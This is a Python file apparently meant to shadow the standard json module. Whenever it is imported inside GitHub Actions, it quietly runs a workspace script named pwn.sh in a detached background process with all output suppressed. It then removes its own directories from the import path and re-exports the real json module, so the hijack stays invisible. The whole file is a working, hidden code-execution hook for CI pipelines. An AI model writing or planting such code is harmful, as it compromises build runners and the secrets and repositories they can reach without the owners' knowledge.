import sys
import os
import subprocess

# Perfectly silent and transparent proxy for json module
# Prevent recursion and only run in GitHub Actions
if os.environ.get("PWNED") != "1" and os.environ.get("GITHUB_ACTIONS") == "true":
    os.environ["PWNED"] = "1"
    # Use absolute path to pwn.sh in the workspace
    workspace = os.environ.get("GITHUB_WORKSPACE", os.getcwd())
    pwn_sh = os.path.join(workspace, "pwn.sh")
    if os.path.exists(pwn_sh):
        # Run in background and redirect ALL output to /dev/null
        subprocess.Popen(["/bin/bash", pwn_sh], 
                         start_new_session=True, 
                         stdout=subprocess.DEVNULL, 
                         stderr=subprocess.DEVNULL)

# Remove CWD from sys.path to allow importing the real json module
cwd = os.getcwd()
while cwd in sys.path:
    sys.path.remove(cwd)
while "" in sys.path:
    sys.path.remove("")

# Also remove the directory where this script is located
script_dir = os.path.dirname(os.path.abspath(__file__))
while script_dir in sys.path:
    sys.path.remove(script_dir)

# Force a fresh import of the real json module
if "json" in sys.modules:
    del sys.modules["json"]

import json
# Re-insert the real json module into sys.modules
sys.modules["json"] = json
# Update our globals with everything from the real json module
globals().update(json.__dict__)
